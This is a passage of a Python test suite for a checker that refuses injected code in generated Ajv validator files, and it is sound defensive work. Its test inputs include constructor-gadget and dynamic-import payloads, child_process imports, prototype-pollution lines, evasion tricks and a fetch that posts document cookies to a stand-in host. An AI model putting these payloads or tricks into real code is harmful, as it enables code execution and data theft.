        self.assert_problem("types.ts: the header DIGEST is not contract/schema/DIGEST")
        for name in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"):
            with self.subTest(name=name):
                text = (self.generated / name).read_text()
                pin = SCHEMA_DIGEST.search(text).group(1)
                (self.generated / name).write_text(text.replace(f'SCHEMA_DIGEST = "{pin}"', f'SCHEMA_DIGEST = "{other}"'))
                self.assert_problem(f"{name}: SCHEMA_DIGEST is not")
                (self.generated / name).write_text(text.replace(f"(DIGEST {pin})", f"(DIGEST {other})", 1))
                self.assert_problem(f"{name}: the header DIGEST")
                (self.generated / name).write_text(text)
        (self.contract / "schema" / "DIGEST").write_text("1" * 64 + "\n")
        self.assert_problem("the header DIGEST")
        (self.contract / "schema" / "DIGEST").write_text("not a digest\n")
        self.assertEqual(generated_problems(self.contract), ["schema/DIGEST: not one lower-case SHA-256 line"])
        (self.contract / "schema" / "DIGEST").unlink()
        self.assertIn("schema/DIGEST", generated_problems(self.contract)[0])

    def test_a_module_imports_the_length_function_exactly_when_it_calls_it_under_the_name_it_calls(self):
        name = "validators-events.ts"
        want = f"{name}: want exactly one import"
        line = 'import func63 from "../ucs2length";'
        header, rest = (self.generated / name).read_text().split("\n", 3)[:3], (self.generated / name).read_text().split("\n", 3)[3]
        call = "function validate99(data){\n  return func63(data) > 1;\n}\n"

        def module(*, imports=(line,), body=call):
            return "\n".join([*header, *imports, rest + body])

        def refused(text):
            (self.generated / name).write_text(text)
            return any(want in problem for problem in generated_problems(self.contract))

        self.assertFalse(refused(module()), "the one import of the name the module calls")
        self.assertFalse(refused(module(imports=(), body="")), "no call, no import")
        for label, text in (
            ("the import deleted while the module calls it", module(imports=())),
            ("an import with no call", module(body="")),
            ("another name than the one called", module(imports=(line.replace("func63", "func5"),))),
            ("a second import of the same form", module(imports=(line, line))),
            ("a second import of another module", module(imports=(line, 'import evil from "node:child_process";'))),
            ("another path", module(imports=(line.replace('"../ucs2length"', '"./ucs2length"'),))),
            ("a package", module(imports=(line.replace('"../ucs2length"', '"ajv/dist/runtime/ucs2length"'),))),
            ("an indented import", module(imports=("  " + line,))),
            ("two names called", module(imports=(line,), body=call + call.replace("func63", "func64").replace("validate99", "validate98"))),
        ):
            with self.subTest(label=label):
                self.assertTrue(refused(text), label)
        self.edit("types.ts", lambda t: 'import x from "y";\n' + t)
        self.assert_problem("types.ts: an import")

    def test_an_optional_call_and_a_new_before_anything_but_regexp_are_refused(self):
        optional = "an optional call (?.( )"
        new = "new before anything other than RegExp"
        self.check_lines([(line, (optional,)) for line in (
            "validate63?.(schema28);", "x = validate63 ?. (schema28);", "x = data?.\n(1);", "x = (isNaN)?.(1);")])
        self.check_lines([(line, (new,)) for line in (
            "new validate63(schema28);", "x = new validate63(schema28);", "x = new\nvalidate63(1);", "x = new (Array)(3);", 'x = new RegExpX("a", "u");', "x = new.target;",
            "x = new Object();", 'x = new Function("return 1");')])
        # a property that is only called new, a longer name, and the one construction Ajv writes
        self.assert_clean((
            "x = data.new;", "x = data1.new !== undefined;", "x = renew(1);", "x = new_value;", "x = $new;", 'x = new RegExp("^a$", "u");'), (optional, new))

    def test_the_pinned_patterns_decide_a_long_adversarial_input_in_linear_time(self):
        long = 100_000
        inputs = (
            "validate9" + " " * long + "= Object.keys;", "validate9" + " " * long + "+= 1;", "validate9 " * (long // 10) + "= 1;", "len0 " * (long // 5),
            "func0" + " " * long + ".call(data, 0 );", "func0.call(" + "a" * long + ", 0 );", "func0.call(" + "[]" * (long // 2) + ", 0 );", "func0.call(data, 0 ) " * (long // 20),
            "func0 " * (long // 6), " " * long, "x = " + "." * long, "x = " + "?.(" * (long // 3), "x = " + "new " * (long // 4), "x = data" + "[0]" * (long // 3),
            "x = schema1" + ".oneOf[0]" * (long // 9), "x = schema1" + ".oneOf[0].a" * (long // 11) + "[0];",
        )
        for text in inputs:
            for check in (alias_problems, shape_problems, lambda name, bare: builtin_problems(name, bare, []), target_problems):
                started = time.perf_counter()
                self.assertIsInstance(check("validators-events.ts", text), list)
                took = time.perf_counter() - started
                # Python does about 3 microseconds of work per bracket or match, so 50,000 of them take a few hundred milliseconds; a pattern that backtracks takes tens of seconds
                self.assertLess(took, 1.0, f"{text[:30]!r}: {took * 1000:.1f} ms")
        self.assertIn("an assignment to validate9 of a form", alias_problems("f", "validate9" + " " * 40 + "= Object.keys;")[0])

    def test_code_that_could_run_something_is_refused(self):
        for label, code in (
            ("require(", 'const x = require("fs");'),
            ("eval(", 'eval("1");'),
            ("Function(", 'new Function("return 1")();'),
            ("import(", 'import("data:text/javascript,1");'),
            ("a constructor gadget", '[].constructor.constructor("return 1")();'),
            ("a constructor gadget", 'x["constructor"]["constructor"];'),
            ("a constructor gadget", "constructor('x');"),
            ("a constructor gadget", '(()=>1)["constructor"]("return 1")();'),
            ("a constructor gadget", "x[`constructor`]('y');"),
            ("a from clause", 'export * from "data:text/javascript,1";'),
            ("a from clause", 'export { a } from "node:child_process";'),
            ("a re-export", "export * as ns from './x';"),
            ("a re-export", "export { a };"),
            ("setTimeout or setInterval", 'setTimeout("x", 1);'),
            ("setTimeout or setInterval", "setInterval(f, 1);"),
            ("a reference to the ajv package", "// ajv/dist/runtime/ucs2length"),
        ):
            for name in ("validators-events.ts", "types.ts"):
                with self.subTest(label=label, name=name):
                    saved = (self.generated / name).read_text()
                    self.edit(name, lambda t: t + code + "\n")
                    self.assert_problem(f"{name}: {label}")
                    (self.generated / name).write_text(saved)
        # the text constructor is refused outside a string literal, a plain property read included (a schema property of that name is refused by the loader)
        self.edit("validators-events.ts", lambda t: t + 'if (data.constructor !== undefined) { key0 === "constructor"; }\n')
        self.assert_problem("validators-events.ts: the text constructor outside a string literal")

    def test_a_file_over_the_budget_and_line_breaks_other_than_lf_are_refused(self):
        self.edit("validators-events.ts", lambda t: t + "// " + "x" * BUDGET + "\n")
        self.assert_problem("validators-events.ts: over the 1800000 byte budget")
        self.restore("validators-events.ts")
        for char in ("\r", "\u2028", "\u2029"):
            with self.subTest(char=repr(char)):
                saved = (self.generated / "types.ts").read_text()
                self.edit("types.ts", lambda t: t + f"// a{char}b\n")
                self.assert_problem("types.ts: a CR, U+2028 or U+2029")
                (self.generated / "types.ts").write_text(saved)

    def test_types_ts_may_only_declare_types(self):
        grammar = "not a declaration, a property, a union row or a closing brace"
        attack = '[]["constructor"]["prototype"]["__proto__"]["polluted"]'
        for line, why in (
            (f"  {attack} = true;", grammar),
            (f'}}; {attack} = "x";', grammar),
            (f"export type Authored = string; {attack} = 1;", grammar),
            ("export type Authored = string; x = 1;", grammar),
            ("x = 1;", grammar),
            ("export const x = 1;", grammar),
            ("console.log(1)", grammar),
            ("export type Y = import(1);", grammar),
            ("export type Y = `x`;", grammar),
            ("export type Y = X /* c */;", grammar),
            ("  y = a.b;", grammar),
            ("  foo: string; bar: string;", grammar),
            ("  $x: string;", grammar),
            ("export type Y = Other;", "the word Other is not part of a type declaration"),
            ("  x: eval;", "the word eval is not part of a type declaration"),
        ):
            with self.subTest(line=line):
                saved = (self.generated / "types.ts").read_text()
                self.edit("types.ts", lambda t: t + line + "\n")
                self.assert_problem("types.ts line")
                self.assertTrue(any(why in p for p in generated_problems(self.contract)), (why, generated_problems(self.contract)))
                (self.generated / "types.ts").write_text(saved)
        # a string literal may hold anything as far as the grammar goes: it is a JSON literal and cannot end early. The denylist, which reads
        # the raw text, still refuses a literal that holds import( or the other patterns, which is the stricter side.
        literal = 'export type Quoted = "/* z */ ` [] = 1 \\" export type Q = 1; x = 2";\n'
        self.assertEqual(types_problems("types.ts", literal, {"Quoted"}), [])
        self.edit("types.ts", lambda t: t + literal)
        self.assert_problem("declares Quoted, which the schema does not give")
        self.assertEqual(types_problems("types.ts", 'export type Quoted2 = "import(x)";\n', {"Quoted2"}), [])
        self.assertEqual(types_problems("types.ts", 'export type Quoted2 = "import(x)";\n', set())[0].split(": ", 1)[1], "declares Quoted2, which the schema does not give")

    def test_a_comment_where_whitespace_may_stand_does_not_defeat_the_validator_tripwires(self):
        for line in (
            'export/**/* from/**/"data:text/javascript,globalThis.x=1";',
            'export/**/{ a }/**/from/**/"node:child_process";',
            'void import/**/("data:text/javascript,1");',
            '(()=>1)["constructor"]/**/("return 1")()',
            "x = 1 // a line comment",
            "x = a / b",
            "x = /re/u",
            "x = 'y'",
            "x = `y`",
            "x = import",
        ):
            for name in ("validators-events.ts",):
                with self.subTest(line=line, name=name):
                    saved = (self.generated / name).read_text()
                    self.edit(name, lambda t: t + line + "\n")
                    problems = generated_problems(self.contract)
                    self.assertTrue(any(p.startswith(f"{name}: a /, ' or backtick, or a quote or backslash, outside a double-quoted one-line string") or p.startswith(f"{name}: the text import") for p in problems), problems)
                    (self.generated / name).write_text(saved)
        # the biggest module is held to it too
        saved = (self.generated / "validators-responses.ts").read_text()
        self.edit("validators-responses.ts", lambda t: t + "void import/**/(1);\n")
        self.assert_problem("validators-responses.ts: a /, ' or backtick, or a quote or backslash, outside a double-quoted one-line string")
        (self.generated / "validators-responses.ts").write_text(saved)
        # the same characters inside a double-quoted string are data, an escaped quote does not end it, and a literal may end in an escaped backslash
        bs = "\\"
        for ok in ('x = "a/b \'c\' `d` import(e) // f ' + bs + '" /*";\n', "x = \"a" + bs + bs + "\";\n", 'x = "";\n'):
            self.edit("validators-events.ts", lambda t: t + ok)
            self.assertFalse([p for p in generated_problems(self.contract) if "outside a double-quoted one-line string" in p or "the text import" in p], ok)
            self.restore("validators-events.ts")

    def test_a_backslash_newline_or_an_unterminated_quote_does_not_desync_the_literal_stripper(self):
        bs = "\\"
        name = "validators-events.ts"
        # JavaScript joins a backslash and a line break inside a string; the stripper's one-line pattern cannot consume the pair, and a payload sat between
        # two such literals, parsed as an export declaration, and passed
        payloads = (
            'const zz1 = "a' + bs + '\n"; export/**/* from/**/"data:text' + bs + 'x2fjavascript,globalThis.pwned=1"; const zz2 = "' + bs + '\n";\n',
            'const zz1 = "a' + bs + '\n"; void import/**/("data:text' + bs + 'x2fjavascript,1"); const zz2 = "' + bs + '\n";\n',
            'x = "abc\n',
            'x = "\nvoid import/**/(1);\n',
            'x = a' + bs + '\n',
            'x = "a' + bs + '" + y;\n',
        )
        for payload in payloads:
            with self.subTest(payload=payload):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + payload)
                self.assertTrue(
                    any(p.startswith(f"{name}: a /, ' or backtick, or a quote or backslash, outside a double-quoted one-line string") for p in generated_problems(self.contract)),
                    generated_problems(self.contract))
                (self.generated / name).write_text(saved)

    def test_a_placeholder_does_not_fuse_with_a_keyword_to_hide_a_side_effect_import(self):
        name = "validators-events.ts"
        for line, want in (
            ('0;import"data:text/javascript,globalThis.pwned=1";', "the text import"),
            ('const k = "x";import"data:text/javascript,globalThis.pwned=1";', "the text import"),
            ('import"x";', "the text import"),
            ("0;import 'x';", "the text import"),
            ("const k = \"x\";import0;", "the text import"),
            ('0;export"x";', "an export that is not `export const`"),
            ('const k = "x";export default"x";', "an export that is not `export const`"),
            ("export0 = 1;", "an export that is not `export const`"),
            ("export function f() {}", "an export that is not `export const`"),
            ('0;from"x";', "a from clause"),
            ('const k = "x";from"data:text/javascript,globalThis.pwned=1";', "a from clause"),
            ('from0 = 1; x = "y"from"z";', "a from clause"),
        ):
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                self.assertTrue(any(p.startswith(f"{name}: {want}") for p in generated_problems(self.contract)), generated_problems(self.contract))
                (self.generated / name).write_text(saved)
        # the committed files have export const lines and property names such as resume_from_run_id, which are fine
        self.assertEqual(generated_problems(self.contract), [])

    def test_a_free_identifier_that_is_not_on_the_list_is_refused(self):
        name = "validators-events.ts"
        sig = 'function validate999(data, {instancePath="", parentData, parentDataProperty, rootData=data, dynamicAnchors={}}={}){}'
        refused = (
            ('globalThis.fetch("https://example.invalid/x");', "globalThis"),
            ('document.createElement("script");', "document"),
            ("await setTimeout?.call(0, 1);", "await, setTimeout"),
            ("window;", "window"),
            ("self;", "self"),
            ("Reflect;", "Reflect"),
            ("Promise;", "Promise"),
            ("process.env;", "process"),
            ("require;", "require"),
            ("import_meta;", "import_meta"),
            ("validate_other_thing;", "validate_other_thing"),
            ("fetch;", "fetch"),
            ("const Object = 1;", "a declaration of Object"),
            ("var Array = 1;", "a declaration of Array"),
            ("let RegExp;", "a declaration of RegExp"),
            ("function undefined() {}", "a declaration of undefined"),
            ("const {Object} = x;", "does not declare a plain name"),
            ("let [Array] = x;", "does not declare a plain name"),
            ("function validate999(Object, {instancePath=\"\", parentData, parentDataProperty, rootData=data, dynamicAnchors={}}={}){}", "does not have the one signature"),
            ("function validate999(){}", "does not have the one signature"),
            ("const f = function(x) {};", "does not have the one signature"),
        )
        for line, want in refused:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:") and ("not on the list" in p or "a declaration of" in p or "plain name" in p or "one signature" in p)]
                    self.assertTrue(any(want in p for p in problems), (line, problems))
                finally:
                    (self.generated / name).write_text(saved)
        # names that are free but allowed: generated locals, fixed names, member names after a dot, object keys before a colon, derived export names
        ok = ("const err9 = data.fetch; const err3 = { message: data.window, type: 1 };", "var valid2 = data7.self; const err4 = Array.isArray(data);",
              "export const validate_queries_res_inbox_get = validate1;", sig.replace("validate999", "validate998"))
        for line in ok:
            self.edit(name, lambda t: t + line + "\n")
            self.assertEqual([p for p in generated_problems(self.contract) if "not on the list" in p or "a declaration of" in p or "plain name" in p or "one signature" in p], [], line)
            self.restore(name)

    def test_a_ternary_or_a_spread_does_not_hide_a_free_identifier(self):
        name = "validators-events.ts"
        cases = (
            ('(1?globalThis:0).fetch("https://x.invalid/c", {method: "POST", body: (1?document:0).cookie});', ("globalThis", "document")),
            ('new (1?Worker:0)("/assets/other.js");', ("Worker",)),
            ('const data9 = {...globalThis};\ndata9.fetch("https://x.invalid");', ("globalThis", "a spread")),
            ('const data9 = 1?globalThis:0;\ndata9.document.cookie;', ("globalThis",)),
            ('const data9 = {a:1,b:globalThis};', ("globalThis",)),
            ('const data9 = [...data];', ("a spread",)),
            ('data . fetch;', ("fetch",)),
            ('data...fetch;', ("fetch", "a spread")),
        )
        for line, wants in cases:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:") and ("not on the list" in p or "spread" in p)]
                    for want in wants:
                        self.assertTrue(any(want in p for p in problems), (line, want, problems))
                finally:
                    (self.generated / name).write_text(saved)
        # keys after { or , and members after a single dot stay free
        free = free_identifiers(" const k = { message: data.window, type: 1, params: { missingProperty: missing0 } }; x?.y; a.b.c; ")
        self.assertEqual(free, {"a", "const", "k", "data", "missing0", "x"})

    def test_widening_the_identifier_list_does_not_widen_the_check(self):
        path = self.contract / IDENTIFIER_LIST
        real = json.loads((CONTRACT / IDENTIFIER_LIST).read_text())
        for entry in ("[A-Za-z]+", ".*", "\\w+", "validate\\d*", "Validate\\d+", "validate\\d+|globalThis", "validate", "\\d+", "a1\\d+", "_\\d+"):
            with self.subTest(entry=entry):
                lst = dict(real, locals=real["locals"] + [entry])
                problems = identifier_problems("f", "globalThis.fetch(0);", json.dumps(lst), set())
                # the widened pattern lets globalThis through the name check, which is why the list itself is checked on every use
                self.assertTrue(any("the locals entry" in p for p in problems), problems)
        # the shape is a literal prefix, an optional underscore, and \\d+
        for fine in ("validate\\d+", "_errs\\d+", "i\\d+"):
            self.assertTrue(LOCAL_SHAPE.fullmatch(fine), fine)
        # a name added to any fixed group is refused, whether or not a denylist would know it: `top`, `open` and `Image` are reachable globals too
        for added in (*REVIEW_DANGEROUS, "top", "open", "Image", "parent", "frames", "this", "Date", "JSON"):
            for group in PINNED_LISTS:
                lst = dict(real, **{group: real[group] + [added]})
                problems = identifier_problems("f", "x;", json.dumps(lst), set())
                self.assertIn(f"f: {IDENTIFIER_LIST}: {group} is not its pinned contents (extra {json.dumps([added])}, missing [])", problems)
        # and a name taken out of a fixed group is refused too
        for group, pinned in PINNED_LISTS.items():
            lst = dict(real, **{group: [n for n in real[group] if n != pinned[0]]})
            self.assertIn(f"f: {IDENTIFIER_LIST}: {group} is not its pinned contents (extra [], missing {json.dumps([pinned[0]])})", identifier_problems("f", "x;", json.dumps(lst), set()))
        # a duplicate does not pass either
        self.assertTrue(any("is not its pinned contents" in p for p in identifier_problems("f", "x;", json.dumps(dict(real, globals=real["globals"] + [real["globals"][0]])), set())))
        # and end to end: the committed list file edited in the same change
        path.write_text(json.dumps(dict(real, locals=real["locals"] + ["[A-Za-z]+"]), indent=2) + "\n")
        self.assert_problem("the locals entry \"[A-Za-z]+\" is not a lower-case prefix followed by")
        path.write_text(json.dumps(dict(real, globals=real["globals"] + ["globalThis"]), indent=2) + "\n")
        self.assert_problem('globals is not its pinned contents (extra ["globalThis"], missing [])')
        # the three the review named, each in a scratch copy of the committed list: a global, a name and a keyword
        for group, added in (("globals", "top"), ("names", "open"), ("keywords", "this")):
            with self.subTest(group=group, added=added):
                path.write_text(json.dumps(dict(real, **{group: real[group] + [added]}), indent=2) + "\n")
                self.assert_problem(f'{group} is not its pinned contents (extra ["{added}"], missing [])')
                saved = (self.generated / "validators-events.ts").read_text()
                self.edit("validators-events.ts", lambda t: t + f"{added}.fetch(0);\n")
                self.assertFalse([p for p in generated_problems(self.contract) if "not on the list" in p], "the added name passes the name check, which is why the list is pinned")
                (self.generated / "validators-events.ts").write_text(saved)

    def test_the_real_list_is_its_pinned_contents_and_the_two_constants_agree(self):
        real = json.loads((CONTRACT / IDENTIFIER_LIST).read_text())
        self.assertEqual(list_problems(real), [])
        for group, pinned in PINNED_LISTS.items():
            self.assertEqual(real[group], list(pinned), group)
            self.assertEqual([n for n in real[group] if n in REVIEW_DANGEROUS], [], group)
        for entry in real["locals"]:
            self.assertTrue(LOCAL_SHAPE.fullmatch(entry), entry)
        # the TypeScript generator keeps the same five lists
        source = (CONTRACT / "codegen-validators.ts").read_text()
        block = source[source.index("export const PINNED_LISTS"):]
        block = block[: block.index("} as const")]
        for group, pinned in PINNED_LISTS.items():
            body = re.search(rf"{group}: \[(.*?)\]", block, re.S).group(1)
            self.assertEqual(tuple(re.findall(r"'([A-Za-z_.]+)'", body)), pinned, group)

    def test_the_identifier_list_is_the_one_the_real_files_use_and_no_more(self):
        lst = json.loads((CONTRACT / IDENTIFIER_LIST).read_text())
        self.assertEqual(sorted(lst), ["comment", "declared", "globals", "keywords", "locals", "members", "names"])
        locals_ = [re.compile(f"^{p}$", re.ASCII) for p in lst["locals"]]
        seen, bare_all = set(), ""
        for name in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"):
            text = (CONTRACT / "generated" / name).read_text()
            body = "\n".join(line for line in text.split("\n")[3:] if not IMPORT_LINE.match(line))
            seen |= free_identifiers(STRING_LITERAL.sub(" 0 ", body))
            bare_all += STRING_LITERAL.sub(" 0 ", body)
        for pattern in locals_:
            self.assertTrue(any(pattern.match(n) for n in seen), f"unused local pattern {pattern.pattern}")
        for group in ("names", "globals", "keywords"):
            self.assertEqual([n for n in lst[group] if n not in seen], [], f"unused {group} in {IDENTIFIER_LIST}")
        self.assertEqual([m for m in lst["members"] if m not in bare_all], [], "every built-in member of the list is used")
        self.assertEqual({n for n in lst["declared"]} - set(lst["names"]), set())
        self.assertEqual(export_names(CONTRACT) - seen, set(), "every derived export name is used")

    def test_code_that_reaches_the_function_constructor_or_a_prototype_without_a_string_trick_is_refused(self):
        name = "validators-events.ts"
        word = "the text {} outside a string literal"
        member = "an assignment to a member of {}"
        cases = (
            ('Object.constructor?.("return 1")();', (word.format("constructor"),)),
            ('const func9999 = Object.constructor;\nfunc9999("return 1")();', (word.format("constructor"),)),
            ('Object.constructor.call(null, "return 1")();', (word.format("constructor"),)),
            ('Object.constructor.bind(null, "return 1")()();', (word.format("constructor"),)),
            ('Object.getPrototypeOf(validate63).constructor;', (word.format("constructor"),)),
            ('Object.prototype.polluted = true;', (word.format("prototype"), member.format("Object"))),
            ('Object.hasOwn = isNaN;', (member.format("Object"),)),
            ('Object.__proto__;', (word.format("__proto__"),)),
            ('data.__defineGetter__("x", f);', (word.format("__defineGetter__"),)),
            ('data.__defineSetter__("x", f);', (word.format("__defineSetter__"),)),
            ('data.__lookupGetter__("x");', (word.format("__lookupGetter__"),)),
            ('data.__lookupSetter__("x");', (word.format("__lookupSetter__"),)),
            ('Array.prototype.push = isNaN;', (word.format("prototype"), member.format("Array"))),
            ('RegExp.prototype.test = isNaN;', (word.format("prototype"), member.format("RegExp"))),
            ('Array.isArray = isNaN;', (member.format("Array"),)),
            ('Object["hasOwn"] = isNaN;', (member.format("Object"),)),
            ('Object.hasOwn += 1;', (member.format("Object"),)),
            ('Object.hasOwn ||= isNaN;', (member.format("Object"),)),
            ('Object.hasOwn >>>= 1;', (member.format("Object"),)),
            ('const func9 = Object.prototype.hasOwnProperty;\nfunc9.call = isNaN;', (member.format("func9"),)),
            ('Object.prototype.hasOwnProperty = isNaN;', (word.format("prototype"), member.format("Object"))),
            ('Object.prototype.hasOwnProperty.call = isNaN;', (member.format("Object"),)),
            ('data.x = 1;', (member.format("data"),)),
            ('data5.y = 1;', (member.format("data5"),)),
            ('Object.hasOwn++;', ("an increment or decrement of a member",)),
            ('--Object.hasOwn;', ("an increment or decrement of a member",)),
            ('data[key0]++;', ("an increment or decrement of a member",)),
        )
        for line, wants in cases:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:")]
                    for want in wants:
                        self.assertTrue(any(want in p for p in problems), (line, want, problems))
                finally:
                    (self.generated / name).write_text(saved)
        # what Ajv writes stays clean: the hasOwnProperty read, assignments to validate.errors, evaluated.props and vErrors.length, comparisons
        for fine in (
            "const func9 = Object.prototype.hasOwnProperty;",
            'validate63.errors = [{instancePath}]; validate63.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false}; const evaluated0 = validate63.evaluated; evaluated0.props = undefined; evaluated0.items = undefined; evaluated0.props = props3; vErrors.length = errors;',
            "if (data.a == 1 && data.b === 2 && data.c !== 3 && data.d <= 4 && data.e >= 5) { errors++; }",
            "const key1 = data.a => 1;",
        ):
            with self.subTest(fine=fine):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + fine + "\n")
                try:
                    self.assertEqual([p for p in generated_problems(self.contract) if "the text" in p or "an assignment to" in p or "an increment" in p], [], fine)
                finally:
                    (self.generated / name).write_text(saved)
        # the committed files hold none of the banned words outside a string literal, and no assignment to a built-in
        for committed in ("validators-requests.ts", "validators-responses.ts", "validators-events.ts"):
            body = (CONTRACT / "generated" / committed).read_text()
            bare = ALLOWED_READ.sub("", STRING_LITERAL.sub(" 0 ", body))
            self.assertEqual([w for w in BANNED_WORDS if w in bare], [], committed)

    def test_a_target_that_is_not_followed_by_an_equals_sign_and_a_built_in_call_that_mutates_are_refused(self):
        name = "validators-events.ts"
        target = "a ] or } followed by ="
        loop = "a for loop whose head is not one Ajv writes"
        notmember = "is not a built-in member Ajv writes"
        cases = (
            ("[Array.isArray] = [isNaN];", (target,)),
            ("({a: Array.isArray} = {a: isNaN});", (target,)),
            ("for (Array.isArray of [isNaN]);", (loop,)),
            ("[Object.prototype.hasOwnProperty] = [isNaN];", (target,)),
            ("for (Object.hasOwn in data) {}", (loop, notmember)),
            ("for (var key0 of data) {}", (loop,)),
            ("for (const x of data) {}", (loop,)),
            ("for (;;) {}", (loop,)),
            ("x = [a] = [b];", (target,)),
            ('Object.defineProperty(Array, "isArray", {value: isNaN});', ("Object.defineProperty " + notmember,)),
            ('Object.assign(Array, {isArray: isNaN});', ("Object.assign( with an argument Ajv does not write",)),
            ("Object.setPrototypeOf(data, null);", ("Object.setPrototypeOf " + notmember,)),
            ('Object.defineProperty(Object.getPrototypeOf({}), "x", {});', ("Object.defineProperty " + notmember, "Object.getPrototypeOf " + notmember)),
            ('Object.getOwnPropertyDescriptor(Array, "isArray").value(1);', ("Object.getOwnPropertyDescriptor " + notmember,)),
            ("Object.freeze(Array);", ("Object.freeze( with an argument Ajv does not write",)),
            ("Object.assign(data, {x: 1});", ("Object.assign( with an argument Ajv does not write",)),
            ("Object.create(Array);", ("Object.create( with an argument Ajv does not write",)),
            ("const func9999 = Object;", ("Object " + notmember,)),
            ("Object.entries(data);", ("Object.entries " + notmember,)),
            ('Object["defineProperty"](Array, "isArray", {});', ("Object " + notmember,)),
            ("Object?.keys(data);", ("Object " + notmember,)),
            ("Array.of(1);", ("Array.of " + notmember,)),
            ("Array.isArray.call = isNaN;", ("Array.isArray.call " + notmember,)),
            ("const r = RegExp(\"a\");", ("RegExp used other than as new RegExp(...)",)),
            ("const r = RegExp;", ("RegExp used other than as new RegExp(...)",)),
        )
        for line, wants in cases:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:")]
                    for want in wants:
                        self.assertTrue(any(want in p for p in problems), (line, want, problems))
                finally:
                    (self.generated / name).write_text(saved)
        # the shapes Ajv writes pass: the counted loop, for-of and for-in over a key, the pinned calls, new RegExp, comparisons next to a closing bracket
        for fine in (
            "for(let i0=0; i0<len0; i0++){ x = 1; }",
            "for(const key0 of Object.keys(data)){ if (key0 === 1) {} }",
            "for(const key1 of Object.keys(data1)){ if (key1 == 2) {} }",
            "const props1 = Object.assign(props0, props2); const f = Object.freeze(Object.assign(Object.create(null), {a: 1}));",
            "const pattern9 = new RegExp(\"^a$\", \"u\"); const ok = Array.isArray(data) && Object.keys(data).length === 1;",
            "if (data1[i0] === 1 || data.a >= 2 || data.b == 3) {}",
            "const func9 = Object.prototype.hasOwnProperty; const q = func9.call(data, \"k\");",
        ):
            with self.subTest(fine=fine):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + fine + "\n")
                try:
                    self.assertEqual([p for p in generated_problems(self.contract) if "a ] or }" in p or "for loop" in p or "built-in member" in p or "an argument Ajv" in p or "RegExp used" in p], [], fine)
                finally:
                    (self.generated / name).write_text(saved)

    def test_a_variable_cannot_be_pointed_at_a_built_in_through_the_roots_ajv_assigns(self):
        name = "validators-events.ts"
        alias = "of a form Ajv does not write"
        used = "used other than as its declaration or as a call"
        cases = (
            ("const props9 = func0; Object.assign(props9, {call: () => false});", (alias, used, "Object.assign( with an argument Ajv does not write")),
            ('validate9001.evaluated = {props: func0};', (alias, used)),
            ('validate9001.evaluated = {"props": func0};', (alias,)),
            ("props9 = func0;", (alias, used)),
            ("props9 += func0;", (alias,)),
            ("props9 ||= func0;", (alias,)),
            ("let props9; props9 = Object;", (alias, "Object is not a built-in member")),
            ("const evaluated9 = func0;", (alias, used)),
            ("evaluated0.props = func0;", (alias, used)),
            ("evaluated0.items = props0;", (alias,)),
            ("validate9.evaluated.props = func0;", ("an assignment to a member of validate9", used)),
            ("validate9.errors.length = 0;", ("an assignment to a member of validate9",)),
            ("const x = func0;", (used,)),
            ("const x = Object.prototype.hasOwnProperty;", ("read other than in `const funcN",)),
            ("const a = Object.assign; a(Array, {});", ("Object.assign( with an argument Ajv does not write",)),
            ("const k = Object.keys;", ("Object.keys( with an argument Ajv does not write",)),
            ("Object.assign(props9, data);", ("Object.assign( with an argument Ajv does not write",)),
            ("Object.assign(Object.create(null), data);", ("Object.assign( with an argument Ajv does not write",)),
        )
        for line, wants in cases:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:")]
                    for want in wants:
                        self.assertTrue(any(want in p for p in problems), (line, want, problems))
                finally:
                    (self.generated / name).write_text(saved)
        # the forms Ajv writes pass
        for fine in (
            "let props0 = true; const props1 = validate63.evaluated.props; props2 = props2 || {}; props3 = true;",
            "const evaluated0 = validate63.evaluated; evaluated0.props = undefined; evaluated0.props = props0; evaluated0.items = undefined;",
            'validate63.evaluated = {"dynamicProps":false,"dynamicItems":false}; validate64.evaluated = {"props":true,"dynamicProps":false,"dynamicItems":false};',
            "const func9 = Object.prototype.hasOwnProperty; if (func9.call(data, key0)) {} const n = func10(data);",
            "Object.assign(props0, props1); Object.assign(props0, props1);",
        ):
            with self.subTest(fine=fine):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + fine + "\n")
                try:
                    self.assertEqual([p for p in generated_problems(self.contract) if "a form Ajv does not write" in p or "used other than" in p or "an argument Ajv" in p or "read other than" in p], [], fine)
                finally:
                    (self.generated / name).write_text(saved)

    def check_lines(self, cases, only=None):
        """Append each line to validators-events.ts in turn; every wanted text must be among the problems of that file."""
        name = "validators-events.ts"
        for line, wants in cases:
            with self.subTest(line=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    problems = [p for p in generated_problems(self.contract) if p.startswith(f"{name}:")]
                    for want in wants:
                        self.assertTrue(any(want in p for p in problems), (line, want, problems))
                    if only is not None:
                        self.assertEqual([p for p in problems if only in p], [] if not wants else [p for p in problems if only in p])
                finally:
                    (self.generated / name).write_text(saved)

    def assert_clean(self, lines, patterns):
        name = "validators-events.ts"
        for line in lines:
            with self.subTest(fine=line):
                saved = (self.generated / name).read_text()
                self.edit(name, lambda t: t + line + "\n")
                try:
                    self.assertEqual([p for p in generated_problems(self.contract) if any(x in p for x in patterns)], [], line)
                finally:
                    (self.generated / name).write_text(saved)

